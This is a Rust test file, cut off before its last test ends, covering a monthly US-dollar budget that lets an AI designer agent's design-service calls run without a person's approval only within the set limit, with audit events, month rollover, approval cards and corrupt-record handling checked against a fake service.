//! The optional Juice budget, in US dollars: with no budget every design asks; inside the
//! budget a designer's create runs without asking and the budget's answer is recorded like a
//! person's; the create that would go over (all its designs together) asks and says the budget
//! is used up; sharing always asks; spend is the measured balance drop or
//! else count × the known price, recorded per project and calendar month (UTC); and Allow on a
//! design step's card runs exactly the held create, once.
//!
//! Every call goes to the fake Juice. No test reaches the real service or spends money.
#![allow(clippy::disallowed_types)]
#![allow(clippy::unwrap_used, clippy::expect_used)]

mod common;

use std::sync::Arc;

use common::{design_brief, git, pending_task, respond, status, Harness};
use serde_json::{json, Value};
use tamma_connectors::juice::Juice;
use tamma_connectors::testing::juice::FakeJuice;
use tamma_connectors::vault::MemoryVault;
use tamma_workflows::decision::DECISION_MADE_EVENT;
use tamma_workflows::design_tools::DesignAccess;
use tamma_workflows::documents::DocumentTypeKey as K;
use tamma_workflows::tools::ToolCaller;
use tamma_workflows::Workflows;

const PROJECT: &str = "proj";
const CREATE: &str = "juice.create_generation";
/// 2026-11-30T23:00:00Z: an hour before December starts (UTC).
const LATE_NOVEMBER: i64 = 1_796_079_600_000;
const HOUR: i64 = 3_600_000;

/// A well-formed key that exists only in the fake, built at run time.
fn key() -> String {
    format!("ms_live_{}", "budget_fixture_0001_for_tests")
}

struct Fx {
    h: Harness,
    wf: Workflows,
    fake: Arc<FakeJuice>,
}

/// The fake bills $0.04 a design from a $4.00 balance, and its account names both.
fn install(h: Harness, wf: Workflows) -> Fx {
    let f = without_juice(h, wf);
    let juice = Juice::new(f.fake.clone(), Some(Arc::new(MemoryVault::new())));
    juice.set_api_key(&key()).unwrap();
    f.wf.set_design_service(juice);
    f
}

/// As if Juice's connector never opened on this computer: no design service at all.
fn without_juice(h: Harness, wf: Workflows) -> Fx {
    let fake = Arc::new(FakeJuice::new());
    fake.add_api_key(&key());
    fake.set_price_usd(0.04);
    Fx { h, wf, fake }
}

fn fx_on(h: Harness) -> Fx {
    let wf = h.open();
    let f = install(h, wf);
    f.h.clock.set(LATE_NOVEMBER);
    dial(&f.wf, 75);
    f
}

fn fx() -> Fx {
    fx_on(Harness::new())
}

fn dial(wf: &Workflows, value: u8) {
    wf.governance_dial_set(json!({"value": value}), "local:test")
        .unwrap();
}

fn designer(workflow_id: Option<&str>) -> (ToolCaller, DesignAccess) {
    (
        ToolCaller::Agent {
            project_id: PROJECT.into(),
            thread_id: "thread-designer".into(),
        },
        DesignAccess {
            role_allowed: true,
            workflow_id: workflow_id.map(str::to_owned),
        },
    )
}

fn person(confirmed: bool) -> ToolCaller {
    ToolCaller::Person {
        project_id: PROJECT.into(),
        principal: "local:test".into(),
        confirmed,
    }
}

/// US dollars as the answers carry them (rounded to the micro-dollar).
fn usd(v: &Value) -> f64 {
    (v.as_f64().unwrap_or(f64::NAN) * 1e6).round() / 1e6
}

impl Fx {
    fn design(&self, count: u64) -> Value {
        let (caller, access) = designer(None);
        self.wf
            .design_tool_call(
                &caller,
                &access,
                CREATE,
                json!({"prompt": "A pricing page", "count": count}),
            )
            .unwrap()
    }

    fn confirmed(&self, count: u64) -> Value {
        self.wf
            .design_tool_call(
                &person(true),
                &DesignAccess::default(),
                CREATE,
                json!({"prompt": "A page", "count": count}),
            )
            .unwrap()
    }

    fn set_budget(&self, usd: Value) -> Value {
        self.wf
            .design_budget_set(json!({"project_id": PROJECT, "usd": usd}), "local:person")
            .unwrap()
    }

    fn budget(&self) -> Value {
        self.wf
            .design_budget_get(json!({"project_id": PROJECT}))
            .unwrap()
    }

    fn db(&self) -> rusqlite::Connection {
        rusqlite::Connection::open(self.h.base.join("state/workflows/workflows.sqlite")).unwrap()
    }

    fn spent(&self) -> Vec<Value> {
        self.h.events_of("DESIGN.BUDGET.SPENT")
    }

    fn policy(&self, change: impl FnOnce(&mut tamma_workflows::governance::AutonomyPolicy)) {
        let conn = rusqlite::Connection::open(self.h.base.join("state/workflows/workflows.sqlite"))
            .unwrap();
        let body: String = conn
            .query_row("SELECT body FROM policy WHERE id = 1", [], |r| r.get(0))
            .unwrap();
        let mut policy: tamma_workflows::governance::AutonomyPolicy =
            serde_json::from_str(&body).unwrap();
        change(&mut policy);
        conn.execute(
            "UPDATE policy SET body = ?1 WHERE id = 1",
            [serde_json::to_string(&policy).unwrap()],
        )
        .unwrap();
    }
}

fn held(out: &Value) {
    assert_eq!(
        (&out["status"], &out["outcome"]),
        (&json!("needs_you"), &json!("approval_needed")),
        "{out}"
    );
}

#[test]
fn with_no_budget_every_design_still_asks() {
    let f = fx();
    for value in [75, 100] {
        dial(&f.wf, value);
        let out = f.design(1);
        held(&out);
        assert_eq!(out["budget"]["state"], "none", "{out}");
        assert_eq!(out["budget"]["settings"], "automation/design-budget");
    }
    assert_eq!(f.fake.count("create_generation"), 0);
    assert_eq!(f.fake.balance_micros(), 4_000_000, "no money was spent");
    assert!(f.h.events_of("DESIGN.BUDGET.APPROVED").is_empty());
    assert!(f.spent().is_empty());
    let shown = f.budget();
    assert_eq!(shown["state"], "none", "{shown}");
    assert_eq!(usd(&shown["used_usd"]), 0.0);
    assert!(shown.get("limit_usd").is_none() && shown.get("remaining_usd").is_none());
    // The price the account named is known now, and shown.
    assert_eq!(usd(&shown["per_design_usd"]), 0.04);
}

#[test]
fn inside_the_budget_a_design_runs_without_asking_and_the_budget_answer_is_recorded() {
    let f = fx();
    let set = f.set_budget(json!(0.10));
    assert_eq!(usd(&set["limit_usd"]), 0.10, "{set}");
    let out = f.design(2);
    assert_eq!(
        (&out["status"], &out["outcome"]),
        (&json!("completed"), &json!("ok")),
        "{out}"
    );
    assert_eq!(f.fake.count("create_generation"), 1);
    assert_eq!(f.fake.balance_micros(), 3_920_000);
    assert_eq!(out["approved_by"], "budget");
    assert_eq!(usd(&out["budget"]["remaining_usd"]), 0.02, "{out}");

    // The rules still asked; the budget answered that ask, and both are on record.
    let decision_id = out["decision_id"].as_str().unwrap();
    let audit =
        f.h.events_of(DECISION_MADE_EVENT)
            .into_iter()
            .find(|a| a["auditId"] == decision_id)
            .expect("the ask the budget answered is recorded");
    assert_eq!(audit["outcome"], "escalate", "{audit}");
    assert_eq!(audit["actionId"], "design.generation.create");
    let approvals = f.h.events_of("DESIGN.BUDGET.APPROVED");
    assert_eq!(approvals.len(), 1);
    let a = &approvals[0];
    assert_eq!(a["decisionId"], decision_id);
    assert_eq!(a["answeredBy"], "budget");
    assert_eq!(a["rule"], "budget");
    assert_eq!(a["budgetSetBy"], "local:person");
    assert_eq!(a["actionId"], "design.generation.create");
    assert_eq!(a["designs"], 2);
    assert_eq!(usd(&a["estimatedUsd"]), 0.08);
    assert_eq!(usd(&a["limitUsd"]), 0.10);
    assert_eq!(usd(&a["usedUsd"]), 0.0);
    assert_eq!(usd(&a["remainingUsd"]), 0.02);
    assert_eq!(a["period"], "2026-11");
    assert_eq!(a["projectId"], PROJECT);
    // What it spent is the balance drop across the call.
    let spent = f.spent();
    assert_eq!(spent.len(), 1);
    assert_eq!(
        (&spent[0]["source"], usd(&spent[0]["spentUsd"])),
        (&json!("measured"), 0.08)
    );
    assert_eq!(spent[0]["decisionId"], decision_id);
}

#[test]
fn the_budget_answer_is_a_rules_decision_naming_the_rule_and_its_budget_event() {
    let f = fx();
    f.set_budget(json!(1));
    let out = f.design(1);
    assert_eq!(out["approved_by"], "budget", "{out}");
    let approved =
        f.h.events
            .lock()
            .unwrap()
            .iter()
            .find(|e| e.event_type == "DESIGN.BUDGET.APPROVED")
            .map(|e| e.key.to_string())
            .unwrap();
    let decisions = f.h.events_of(DECISION_MADE_EVENT);
    let ask = decisions
        .iter()
        .find(|d| d["auditId"] == out["decision_id"])
        .unwrap();
    // The shared record, unchanged in shape: the ask, then the rules' answer to it.
    let answer = decisions
        .iter()
        .find(|d| d["reasonCode"] == "budget_rule")
        .expect("the budget's answer is a decision record");
    assert_eq!(
        (&answer["decider"], &answer["outcome"], &answer["choice"]),
        (&json!("rules"), &json!("proceed"), &json!("allow_once")),
        "{answer}"
    );
    assert_eq!(
        answer["reason"],
        format!("answered by rule 'budget' (budget event {approved})")
    );
    for key in ["actionId", "level", "dial", "projectId", "runId"] {
        assert_eq!(answer[key], ask[key], "{key}");
    }
    assert_eq!(
        decisions
            .iter()
            .filter(|d| d["reasonCode"] == "budget_rule")
            .count(),
        1
    );
}

#[test]
fn the_create_that_would_cross_the_budget_asks_and_says_the_budget_is_used_up() {
    let f = fx();
    f.set_budget(json!(0.12));
    assert_eq!(f.design(2)["outcome"], "ok");
    // Two more designs would be $0.16 of $0.12: the whole create asks, though one would fit.
    let over = f.design(2);
    held(&over);
    assert_eq!(over["budget"]["state"], "used_up", "{over}");
    assert_eq!(usd(&over["budget"]["remaining_usd"]), 0.04);
    assert_eq!(over["budget"]["settings"], "automation/design-budget");
    assert!(
        over["message"]
            .as_str()
            .unwrap()
            .contains("budget for this month is used up"),
        "{over}"
    );
    assert_eq!(f.fake.count("create_generation"), 1);
    // One design still fits, and then the next asks.
    assert_eq!(f.design(1)["outcome"], "ok");
    let last = f.design(1);
    held(&last);
    assert_eq!(last["budget"]["state"], "used_up");
    assert_eq!(usd(&last["budget"]["remaining_usd"]), 0.0);
    assert_eq!(f.fake.balance_micros(), 3_880_000);
    assert_eq!(f.h.events_of("DESIGN.BUDGET.APPROVED").len(), 2);
    assert_eq!(f.budget()["state"], "used_up");
}

#[test]
fn sharing_a_design_always_asks_whatever_the_budget() {
    let f = fx();
    f.set_budget(json!(50));
    let made = f.design(1);
    let id = made["result"]["data"][0]["id"]
        .as_str()
        .or_else(|| made["result"]["id"].as_str())
        .unwrap()
        .to_owned();
    for value in [75, 94] {
        dial(&f.wf, value);
        let (caller, access) = designer(None);
        let out =
            f.wf.design_tool_call(
                &caller,
                &access,
                "juice.share_generation",
                json!({"id": id}),
            )
            .unwrap();
        held(&out);
        assert!(out.get("budget").is_none(), "{out}");
        assert!(out.get("approved_by").is_none());
    }
    assert_eq!(f.fake.count("share_generation"), 0);
    assert_eq!(f.h.events_of("DESIGN.BUDGET.APPROVED").len(), 1);
}

#[test]
fn the_budget_answers_before_the_automation_tutorial_is_finished() {
    let h = Harness::new();
    let wf = h.open_before_tutorial();
    let f = install(h, wf);
    f.set_budget(json!(10));
    let out = f.design(1);
    assert_eq!(out["outcome"], "ok", "{out}");
    assert_eq!(out["approved_by"], "budget");
}

#[test]
fn without_a_known_price_the_budget_cannot_answer_and_a_402_teaches_the_price() {
    let f = fx();
    // An account that names neither its balance nor a price.
    f.fake.set_account_money(false, false);
    f.set_budget(json!(1));
    let out = f.design(1);
    held(&out);
    assert_eq!(out["budget"]["state"], "unpriced", "{out}");
    assert!(out["budget"].get("settings").is_none());
    // A confirmed create made with no price and no balance: the design counts, the dollars
    // are not known.
    assert_eq!(f.confirmed(1)["outcome"], "ok");
    let unknown = f.spent().pop().unwrap();
    assert_eq!(
        (
            &unknown["source"],
            usd(&unknown["spentUsd"]),
            &unknown["designs"]
        ),
        (&json!("unknown"), 0.0, &json!(1))
    );
    // Out of money: Juice's 402 names the price per design, and Tamma keeps it.
    f.fake.set_credits(0);
    assert_eq!(f.confirmed(1)["outcome"], "out_of_credits");
    f.fake.set_credits(100);
    assert_eq!(usd(&f.budget()["per_design_usd"]), 0.04);
    // Now the budget can answer, and with no balance to measure, the spend is the estimate.
    let ran = f.design(3);
    assert_eq!(ran["approved_by"], "budget", "{ran}");
    let estimated = f.spent().pop().unwrap();
    assert_eq!(
        (&estimated["source"], usd(&estimated["spentUsd"])),
        (&json!("estimated"), 0.12)
    );
}

#[test]
fn a_price_of_nothing_is_never_learned_so_the_budget_still_asks() {
    let f = fx();
    // An account, and then a refusal for want of money, that both say a design costs $0.
    f.fake.set_price_usd(0.0);
    f.set_budget(json!(1));
    let out = f.design(1);
    held(&out);
    assert_eq!(out["budget"]["state"], "unpriced", "{out}");
    f.fake.set_credits(0);
    assert_eq!(f.confirmed(1)["outcome"], "out_of_credits");
    assert!(f.budget().get("per_design_usd").is_none(), "{}", f.budget());
    f.fake.set_credits(100);
    held(&f.design(4));
    assert_eq!(f.fake.count("create_generation"), 1, "only the refused one");
    assert!(f.h.events_of("DESIGN.BUDGET.APPROVED").is_empty());
}

#[test]
fn spend_is_recorded_and_used_and_remaining_follow_the_calendar_month() {
    let f = fx();
    f.set_budget(json!(0.20));
    // A design the person confirmed counts against the month too.
    assert_eq!(f.confirmed(2)["outcome"], "ok");
    assert_eq!(f.design(1)["outcome"], "ok");
    // A create whose reply was lost may have spent: counted. With every read lost too, it is
    // counted at the known price.
    f.fake.set_lose_replies(true);
    assert_eq!(f.design(1)["outcome"], "outcome_unknown");
    f.fake.set_lose_replies(false);
    // A create refused for want of money spent nothing.
    f.fake.set_credits(0);
    assert_eq!(f.design(1)["outcome"], "out_of_credits");
    f.fake.set_credits(100);

    let november = f.budget();
    assert_eq!(november["period"], "month", "{november}");
    assert_eq!(november["period_key"], "2026-11");
    assert_eq!(november["resets_at"], "2026-12-01T00:00:00Z");
    assert_eq!(usd(&november["limit_usd"]), 0.20);
    assert_eq!(usd(&november["used_usd"]), 0.16);
    assert_eq!(usd(&november["remaining_usd"]), 0.04);
    assert_eq!(november["designs"], 4);
    let by: Vec<(String, u64, String, String, f64)> = f
        .spent()
        .iter()
        .map(|e| {
            (
                e["answeredBy"].as_str().unwrap().to_owned(),
                e["designs"].as_u64().unwrap(),
                e["outcome"].as_str().unwrap().to_owned(),
                e["source"].as_str().unwrap().to_owned(),
                usd(&e["spentUsd"]),
            )
        })
        .collect();
    let row = |a: &str, n: u64, o: &str, s: &str, d: f64| {
        (a.to_owned(), n, o.to_owned(), s.to_owned(), d)
    };
    assert_eq!(
        by,
        [
            row("person", 2, "ok", "measured", 0.08),
            row("budget", 1, "ok", "measured", 0.04),
            row("budget", 1, "outcome_unknown", "estimated", 0.04),
        ]
    );
    let last = f.spent().pop().unwrap();
    assert_eq!(last["period"], "2026-11");
    assert_eq!(usd(&last["monthUsedUsd"]), 0.16);
    assert_eq!(usd(&last["remainingUsd"]), 0.04);

    // Past midnight UTC on the first: a new month, nothing used yet.
    f.h.clock.advance(HOUR);
    let december = f.budget();
    assert_eq!(december["period_key"], "2026-12", "{december}");
    assert_eq!(usd(&december["used_usd"]), 0.0);
    assert_eq!(usd(&december["remaining_usd"]), 0.20);
    assert_eq!(f.design(3)["outcome"], "ok");
    let december = f.budget();
    assert_eq!(usd(&december["used_usd"]), 0.12);
    assert_eq!(usd(&december["remaining_usd"]), 0.08);
    assert_eq!(f.spent().pop().unwrap()["period"], "2026-12");
    // Another project's budget and spend are its own.
    let other =
        f.wf.design_budget_get(json!({"project_id": "other"}))
            .unwrap();
    assert_eq!(other["state"], "none");
    assert_eq!(usd(&other["used_usd"]), 0.0);
}

#[test]
fn the_budget_is_set_and_cleared_by_the_person_and_bad_values_are_refused() {
    let f = fx();
    let set = f.set_budget(json!(20));
    assert_eq!(set["state"], "within", "{set}");
    assert_eq!(usd(&set["limit_usd"]), 20.0);
    let events = f.h.events_of("DESIGN.BUDGET.SET");
    assert_eq!(events.len(), 1);
    assert_eq!(events[0]["projectId"], PROJECT);
    assert_eq!(usd(&events[0]["limitUsd"]), 20.0);
    assert_eq!(events[0]["setBy"], "local:person");

    // Off again: every design asks.
    let cleared = f.set_budget(json!(0));
    assert_eq!(cleared["state"], "none", "{cleared}");
    assert_eq!(usd(&f.h.events_of("DESIGN.BUDGET.SET")[1]["limitUsd"]), 0.0);
    held(&f.design(1));

    // The most a budget can be is $10,000 a month, exactly.
    assert_eq!(usd(&f.set_budget(json!(10_000))["limit_usd"]), 10_000.0);
    for bad in [json!(-1), json!("10"), json!(10_000.01), Value::Null] {
        let error =
            f.wf.design_budget_set(json!({"project_id": PROJECT, "usd": bad}), "local:person")
                .unwrap_err();
        assert_eq!(error.code, tamma_core::ErrorCode::InvalidParams, "{bad}");
    }
    for raw in [json!({"usd": 3}), json!({"project_id": "../x", "usd": 3})] {
        assert!(
            f.wf.design_budget_set(raw.clone(), "local:person").is_err(),
            "{raw}"
        );
        assert!(f.wf.design_budget_get(raw.clone()).is_err(), "{raw}");
    }
    assert_eq!(f.h.events_of("DESIGN.BUDGET.SET").len(), 3);
}

// The design step: what the person sees when Tamma asks, and what Allow does.

fn ui_project(repo: &std::path::Path) {
    std::fs::create_dir(repo.join("src")).unwrap();
    std::fs::write(
        repo.join("package.json"),
        r#"{"dependencies":{"svelte":"^5.0.0"}}"#,
    )
    .unwrap();
    std::fs::write(
        repo.join("index.html"),
        "<!doctype html><html lang=\"en\"><body><main><h1>Fixture</h1><button type=\"button\">Save</button></main></body></html>\n",
    )
    .unwrap();
    std::fs::write(
        repo.join("src/theme.css"),
        ":root { --fixture-accent: #315b7d; }\n",
    )
    .unwrap();
    std::fs::write(
        repo.join("src/FixtureButton.svelte"),
        "<button class=\"fixture-button\"><slot /></button>\n",
    )
    .unwrap();
    git(repo, &["add", "-A"]);
    git(
        repo,
        &["commit", "-q", "--no-verify", "-m", "fixture design system"],
    );
}

/// A run held at its design step; returns the workflow id and the step's approval task.
///
/// Only built-in levels exist: the design step asks below `agent.design`'s level (10), as does
/// accepting the documents before it. So the run starts at dial 9, a person accepts each earlier
/// card, and once the design approval is the card waiting the dial goes to 99, so everything
/// after that approval runs by itself.
fn run_at_design(f: &Fx, repo: &std::path::Path) -> (String, Value) {
    dial(&f.wf, 9);
    let run =
        f.wf.workflow_start(
            json!({
                "definition_id": "adl.issue-to-pr",
                "issue_id": "ISSUE-UX-1",
                "project_id": PROJECT,
                "repo_path": repo,
                "test_command": ["true"],
                "brief": "Design a settings screen",
            }),
            "local:test",
        )
        .unwrap();
    assert_eq!(run["status"], "waiting", "{run}");
    let id = run["workflow_id"].as_str().unwrap().to_owned();
    for _ in 0..12 {
        let task = pending_task(&f.wf, &id);
        assert!(task.is_object(), "no card before the design step: {run}");
        if task["action_key"] == "agent-action:design-ux" {
            dial(&f.wf, 99);
            return (id, task);
        }
        respond(&f.wf, &task, "accept", json!({}));
    }
    panic!("the run never asked before its design step");
}

const STEP_ARGS: &str = r#"{"prompt": "A settings screen with two panes", "count": 2}"#;

/// The design step's turn asks Juice for a create; then the step's answer is read.
fn design_step(budget: Option<f64>, spent_before: u64) -> (Fx, Value, Value) {
    design_step_asking(
        budget,
        spent_before,
        serde_json::from_str(STEP_ARGS).unwrap(),
    )
}

fn design_step_asking(budget: Option<f64>, spent_before: u64, args: Value) -> (Fx, Value, Value) {
    let (h, repo) = Harness::new().with_git();
    ui_project(&repo);
    design_step_on(fx_on(h), &repo, budget, spent_before, args)
}

fn design_step_on(
    f: Fx,
    repo: &std::path::Path,
    budget: Option<f64>,
    spent_before: u64,
    args: Value,
) -> (Fx, Value, Value) {
    if let Some(usd) = budget {
        f.set_budget(json!(usd));
    }
    if spent_before > 0 {
        assert_eq!(f.design(spent_before)["outcome"], "ok");
    }
    let (workflow_id, approval) = run_at_design(&f, repo);
    f.h.agent.push_body(K::UxSpec, design_brief());
    let (caller, access) = designer(Some(&workflow_id));
    let out =
        f.wf.design_tool_call(&caller, &access, CREATE, args)
            .unwrap();
    let after = respond(&f.wf, &approval, "accept", json!({}));
    let run = status(&f.wf, after["workflow"]["workflow_id"].as_str().unwrap());
    (f, out, run)
}

fn design_prompts(h: &Harness) -> Vec<String> {
    h.agent
        .calls()
        .into_iter()
        .filter(|c| c.document_type == K::UxSpec)
        .map(|c| c.render_prompt())
        .collect()
}

#[test]
fn with_no_budget_the_design_step_asks_and_points_at_the_budget_setting() {
    let (f, out, run) = design_step(None, 0);
    held(&out);
    assert_eq!(run["status"], "waiting", "{run}");
    let workflow_id = run["workflow_id"].as_str().unwrap();
    let task = pending_task(&f.wf, workflow_id);
    assert_eq!(task["kind"], "escalation", "{task}");
    let budget = &task["subject"]["evidence"]["designBudget"];
    assert_eq!(budget["state"], "none", "{task}");
    assert_eq!(budget["settings"], "automation/design-budget");
    // The card names the create it would allow: its ask, how many designs, and the prompt,
    // which stays out of Tamma's question (the designer wrote it).
    assert_eq!(budget["decision_id"], out["decision_id"], "{task}");
    assert_eq!(
        budget["create"],
        json!({"prompt": "A settings screen with two panes", "count": 2}),
        "{task}"
    );
    let summary = task["summary"].as_str().unwrap();
    assert!(
        summary.contains("The designer asked for 2 designs;"),
        "{summary}"
    );
    assert!(!summary.contains("two panes"), "{summary}");
    assert!(run["accepted"]["ux_design"].is_null());
    // The card's first choice is Allow for this one design.
    let card =
        f.h.events_of("LAWH.DECISION.PUBLISHED")
            .into_iter()
            .find(|d| d["decisionId"] == task["task_id"])
            .expect("the card is published");
    assert_eq!(card["options"][0]["id"], "accept", "{card}");
    assert_eq!(card["options"][0]["label"], "Allow this design");
    assert_eq!(f.fake.count("create_generation"), 0);
}

#[test]
fn with_the_budget_used_up_the_design_step_asks_and_points_at_the_budget_setting() {
    let (f, out, run) = design_step(Some(0.08), 2);
    held(&out);
    let workflow_id = run["workflow_id"].as_str().unwrap();
    let task = pending_task(&f.wf, workflow_id);
    let budget = &task["subject"]["evidence"]["designBudget"];
    assert_eq!(budget["state"], "used_up", "{task}");
    assert_eq!(budget["settings"], "automation/design-budget");
    assert_eq!(usd(&budget["limit_usd"]), 0.08);
    assert_eq!(usd(&budget["remaining_usd"]), 0.0);
    assert!(task["summary"]
        .as_str()
        .unwrap()
        .contains("budget for this month is used up"));
}

#[test]
fn with_room_in_the_budget_the_design_step_does_not_ask() {
    let (f, out, run) = design_step(Some(5.0), 0);
    assert_eq!(out["outcome"], "ok", "{out}");
    assert_eq!(out["approved_by"], "budget");
    let workflow_id = run["workflow_id"].as_str().unwrap();
    // No question for the person: the step went on with its brief.
    assert!(
        !run["accepted"]["ux_design"].is_null(),
        "the brief was accepted: {run}"
    );
    let open =
        f.wf.task_inbox(json!({"workflow_id": workflow_id, "state": "all"}))
            .unwrap();
    assert!(
        open["tasks"]
            .as_array()
            .unwrap()
            .iter()
            .all(|t| t["reason"] != "NeedsPerson"
                && t["subject"]["evidence"].get("designBudget").is_none()),
        "{open}"
    );
}

#[test]
fn allow_on_the_card_runs_exactly_that_create_once() {
    let (f, out, run) = design_step(None, 0);
    held(&out);
    let workflow_id = run["workflow_id"].as_str().unwrap().to_owned();
    let card = pending_task(&f.wf, &workflow_id);
    assert_eq!(f.fake.count("create_generation"), 0);

    // The person answers Allow. The step's next turn finds the design already made.
    f.h.agent.push_body(K::UxSpec, design_brief());
    let after = respond(&f.wf, &card, "accept", json!({}));
    let run = status(&f.wf, after["workflow"]["workflow_id"].as_str().unwrap());
    assert!(!run["accepted"]["ux_design"].is_null(), "{run}");

    // Exactly that create, once: the same prompt and count the designer asked for.
    let creates: Vec<Value> = f
        .fake
        .calls()
        .into_iter()
        .filter(|(tool, _)| tool == "create_generation")
        .map(|(_, args)| args)
        .collect();
    assert_eq!(creates.len(), 1, "{creates:?}");
    let asked: Value = serde_json::from_str(STEP_ARGS).unwrap();
    assert_eq!(creates[0]["prompt"], asked["prompt"]);
    assert_eq!(creates[0]["count"], asked["count"]);
    assert_eq!(f.fake.balance_micros(), 3_920_000);

    // The designer was told, so it does not create it again.
    let prompts = design_prompts(&f.h);
    assert!(
        prompts.last().unwrap().contains("Tamma made it once"),
        "{}",
        prompts.last().unwrap()
    );

    // On record like a person's approval: who answered the ask, then what it spent.
    let allowed = f.h.events_of("DESIGN.APPROVAL.ALLOWED");
    assert_eq!(allowed.len(), 1);
    assert_eq!(allowed[0]["answeredBy"], "local:test");
    assert_eq!(allowed[0]["decisionId"], out["decision_id"]);
    let resolution = allowed[0]["resolutionId"].as_str().unwrap();
    let audit =
        f.h.events_of(DECISION_MADE_EVENT)
            .into_iter()
            .find(|a| a["auditId"] == resolution)
            .unwrap();
    assert_eq!(
        (&audit["outcome"], &audit["decider"], &audit["choice"]),
        (&json!("proceed"), &json!("user"), &json!("allow_once")),
        "{audit}"
    );
    let spent = f.spent();
    assert_eq!(spent.len(), 1);
    assert_eq!(spent[0]["answeredBy"], "person");
    assert_eq!(spent[0]["designs"], 2);
    assert_eq!(spent[0]["decisionId"], out["decision_id"]);

    // Nothing runs it again: driving the run on makes no further create.
    f.wf.workflow_resume(json!({"workflow_id": workflow_id}), "local:test")
        .ok();
    assert_eq!(f.fake.count("create_generation"), 1);
}

#[test]
fn a_long_prompt_is_shown_whole_on_the_card_with_how_many_designs() {
    let prompt = format!("A dashboard. {}", "Make it calm. ".repeat(30));
    // No count: Juice makes one, and the card says so as a field of its own.
    let (f, out, run) = design_step_asking(None, 0, json!({"prompt": prompt}));
    held(&out);
    let task = pending_task(&f.wf, run["workflow_id"].as_str().unwrap());
    let create = &task["subject"]["evidence"]["designBudget"]["create"];
    // Whole, as Allow sends it (the request's outer spaces trimmed).
    assert_eq!(create["prompt"], json!(prompt.trim()), "{task}");
    assert_eq!(create["count"], 1, "{task}");
    assert!(create.get("prompt_cut").is_none(), "{task}");
    assert!(task["summary"]
        .as_str()
        .unwrap()
        .contains("asked for 1 design;"));
}

/// A way to make one stored amount negative.
type Corrupt = (&'static str, fn(&Fx));

#[test]
fn a_negative_stored_amount_is_an_error_not_zero() {
    let corrupt: [Corrupt; 7] = [
        ("price too big", |f| {
            f.db()
                .execute(
                    "INSERT OR REPLACE INTO design_price (id, per_design_micros, source, at)
                     VALUES (1, 5000000000000000000, 'account', '2026-11-30T00:00:00Z')",
                    [],
                )
                .unwrap();
        }),
        ("limit text", |f| {
            f.db()
                .execute(
                    "UPDATE design_budgets SET limit_micros = 'five dollars'",
                    [],
                )
                .unwrap();
        }),
        ("price text", |f| {
            f.db()
                .execute(
                    "INSERT OR REPLACE INTO design_price (id, per_design_micros, source, at)
                     VALUES (1, 'four cents', 'account', '2026-11-30T00:00:00Z')",
                    [],
                )
                .unwrap();
        }),
        ("limit", |f| {
            f.db()
                .execute("UPDATE design_budgets SET limit_micros = -1", [])
                .unwrap();
        }),
        ("set_by", |f| {
            f.db()
                .execute("UPDATE design_budgets SET set_by = X'00'", [])
                .unwrap();
        }),
        ("spend", corrupt_spend),
        ("price", |f| {
            f.db()
                .execute(
                    "INSERT OR REPLACE INTO design_price (id, per_design_micros, source, at)
                     VALUES (1, -1, 'account', '2026-11-30T00:00:00Z')",
                    [],
                )
                .unwrap();
        }),
    ];
    for (which, change) in corrupt {
        let f = fx();
        f.set_budget(json!(5));
        change(&f);
        let get =
            f.wf.design_budget_get(json!({"project_id": PROJECT}))
                .unwrap_err();
        assert!(get.to_string().contains("budget records"), "{which}: {get}");
        // Setting a budget rewrites the budget row, so only the other records stay bad.
        if !matches!(which, "limit" | "limit text" | "set_by") {
            // Setting a new budget does not hide the bad record either.
            let set =
                f.wf.design_budget_set(json!({"project_id": PROJECT, "usd": 6}), "local:person")
                    .unwrap_err();
            assert!(set.to_string().contains("budget records"), "{which}: {set}");
        }
    }
}

#[test]
fn unreadable_budget_records_stop_the_design_step_with_a_card_that_says_so() {
    let (h, repo) = Harness::new().with_git();
    ui_project(&repo);
    let f = fx_on(h);
    corrupt_spend(&f);
    let (workflow_id, approval) = run_at_design(&f, &repo);
    f.h.agent.push_body(K::UxSpec, design_brief());
    let (caller, access) = designer(Some(&workflow_id));
    let out =
        f.wf.design_tool_call(
            &caller,
            &access,
            CREATE,
            json!({"prompt": "A settings screen"}),
        )
        .unwrap();
    held(&out);
    assert_eq!(out["reason"], "budget_unreadable", "{out}");
    let after = respond(&f.wf, &approval, "accept", json!({}));
    let run = status(&f.wf, after["workflow"]["workflow_id"].as_str().unwrap());
    assert_eq!(run["status"], "waiting", "{run}");
    let task = pending_task(&f.wf, &workflow_id);
    let evidence = &task["subject"]["evidence"];
    let question = evidence["question"].as_str().unwrap();
    assert!(
        question.contains("budget records")
            && question.contains("Nothing was sent to Juice")
            && question.contains("Fix or remove the budget records"),
        "{task}"
    );
    // Not a budget card: there is no create to allow.
    assert!(evidence.get("designBudget").is_none(), "{task}");
    assert_eq!(f.fake.count("create_generation"), 0);
}

/// R8-2: the budget answers a design step's create, and the database refuses its spend row.
/// The card says the write failed and what clears it; it does not blame the budget records.
#[test]
fn a_spend_the_database_refused_stops_the_design_step_without_blaming_the_records() {
    let (h, repo) = Harness::new().with_git();
    ui_project(&repo);
    let f = fx_on(h);
    f.set_budget(json!(5));
    f.db()
        .execute_batch(
            "CREATE TRIGGER refuse_spend BEFORE INSERT ON design_spend
             BEGIN SELECT RAISE(ABORT, 'database or disk is full'); END;",
        )
        .unwrap();
    let (workflow_id, approval) = run_at_design(&f, &repo);
    f.h.agent.push_body(K::UxSpec, design_brief());
    let (caller, access) = designer(Some(&workflow_id));
    let out =
        f.wf.design_tool_call(
            &caller,
            &access,
            CREATE,
            json!({"prompt": "A settings screen"}),
        )
        .unwrap();
    held(&out);
    assert_eq!(out["reason"], "budget_unreadable", "{out}");
    assert!(out.get("approved_by").is_none(), "{out}");
    let after = respond(&f.wf, &approval, "accept", json!({}));
    status(&f.wf, after["workflow"]["workflow_id"].as_str().unwrap());
    let task = pending_task(&f.wf, &workflow_id);
    let question = task["subject"]["evidence"]["question"].as_str().unwrap();
    assert!(
        question.contains("could not put this design's spend on record")
            && question.contains("Check that Tamma can write to its database, then answer here")
            && !question.contains("budget records"),
        "{task}"
    );
    assert_eq!(f.fake.count("create_generation"), 0);
}

#[test]
fn after_allow_unreadable_records_still_record_the_spend_without_month_totals() {
    let (f, out, run) = design_step(None, 0);
    held(&out);
    let card = pending_task(&f.wf, run["workflow_id"].as_str().unwrap());
    corrupt_spend(&f);
    f.h.agent.push_body(K::UxSpec, design_brief());
    respond(&f.wf, &card, "accept", json!({}));
    assert_eq!(f.fake.count("create_generation"), 1);
    let spent = f.spent();
    assert_eq!(spent.len(), 1, "{spent:?}");
    // Measured from the balance; no month totals from records that cannot be read.
